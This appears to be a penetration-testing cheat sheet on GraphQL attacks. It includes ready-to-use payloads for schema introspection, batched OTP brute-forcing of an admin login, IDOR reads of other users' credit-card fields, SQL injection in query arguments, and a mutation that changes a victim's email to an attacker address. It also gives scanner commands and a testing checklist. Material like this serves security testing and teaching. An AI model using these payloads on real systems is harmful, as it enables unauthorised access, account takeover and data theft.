# 📊 GraphQL Vulnerabilities

## Overview

GraphQL is an alternative to REST APIs. Its flexible query language and introspection features create unique attack surfaces including information disclosure, batching attacks, injection, and authorization flaws.

---

## Introspection (Schema Discovery)

```graphql
# Full schema dump
{
  __schema {
    types {
      name
      fields {
        name
        type { name kind }
      }
    }
  }
}

# List all queries and mutations
{
  __schema {
    queryType { fields { name } }
    mutationType { fields { name } }
  }
}

# Type details
{
  __type(name: "User") {
    fields {
      name
      type { name }
    }
  }
}
```

---

## Common GraphQL Endpoints

```
/graphql
/api/graphql
/v1/graphql
/query
/graphiql
/console
/playground
/api/v1/graphql
/graph
```

---

## Introspection Bypass (When Disabled)

```graphql
# Try field suggestions — GraphQL often suggests fields even when introspection is off
{ __typename }

# Clairvoyance tool for field enumeration without introspection
clairvoyance -u https://target.com/graphql -w wordlist.txt
```

---

## Batching Attack (Rate Limit Bypass)

GraphQL allows multiple queries in one request:

```graphql
# Brute-force OTP via batched queries
[
  {"query": "mutation { login(user:\"admin\", otp:\"0001\") { token } }"},
  {"query": "mutation { login(user:\"admin\", otp:\"0002\") { token } }"},
  {"query": "mutation { login(user:\"admin\", otp:\"0003\") { token } }"},
  ...1000 more
]
```

---

## IDOR in GraphQL

```graphql
# Fetch another user's data
{
  user(id: "2") {
    email
    name
    creditCard
  }
}
```

---

## SQL / NoSQL Injection via GraphQL

```graphql
{
  user(name: "admin' OR '1'='1") {
    email
    password
  }
}
```

---

## Deprecated / Hidden Fields

```graphql
{
  __schema {
    types {
      name
      fields(includeDeprecated: true) {
        name
        isDeprecated
        deprecationReason
      }
    }
  }
}
```

---

## Aliases to Bypass Field Limits

```graphql
{
  user1: user(id: "1") { email }
  user2: user(id: "2") { email }
  user3: user(id: "3") { email }
}
```

---

## Mutation Injection

```graphql
mutation {
  updateUser(
    id: "VICTIM_ID",
    email: "attacker@evil.com"
  ) {
    id email
  }
}
```

---

## Tools

```bash
# InQL Burp extension – full GraphQL analysis
# Install via BApp Store → "InQL"

# GraphQL Voyager – visualize schema
# https://ivangoncharov.github.io/graphql-voyager/

# Altair GraphQL Client – testing client

# Clairvoyance – wordlist-based field enum
pip install clairvoyance
clairvoyance -u https://target.com/graphql -w wordlist.txt -o schema.json

# graphql-cop – security testing
pip install graphql-cop
graphql-cop -t https://target.com/graphql
```

---

## Checklist

- [ ] Find GraphQL endpoint (check common paths)
- [ ] Run introspection query to dump schema
- [ ] Identify sensitive mutations (createUser, updatePassword, etc.)
- [ ] Test for IDOR by changing object IDs in queries
- [ ] Test batching for rate-limit bypass (OTP brute-force)
- [ ] Check for injection in string parameters
- [ ] Look for deprecated or hidden fields
- [ ] Test authorization on mutations with different auth tokens
- [ ] Try unauthenticated introspection

---

## References

- [HackTricks - GraphQL](https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/graphql)
- [PayloadsAllTheThings - GraphQL](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/GraphQL%20Injection)
- [graphql-cop](https://github.com/nicholasaleks/graphql-cop)
- [InQL](https://github.com/doyensec/inql)
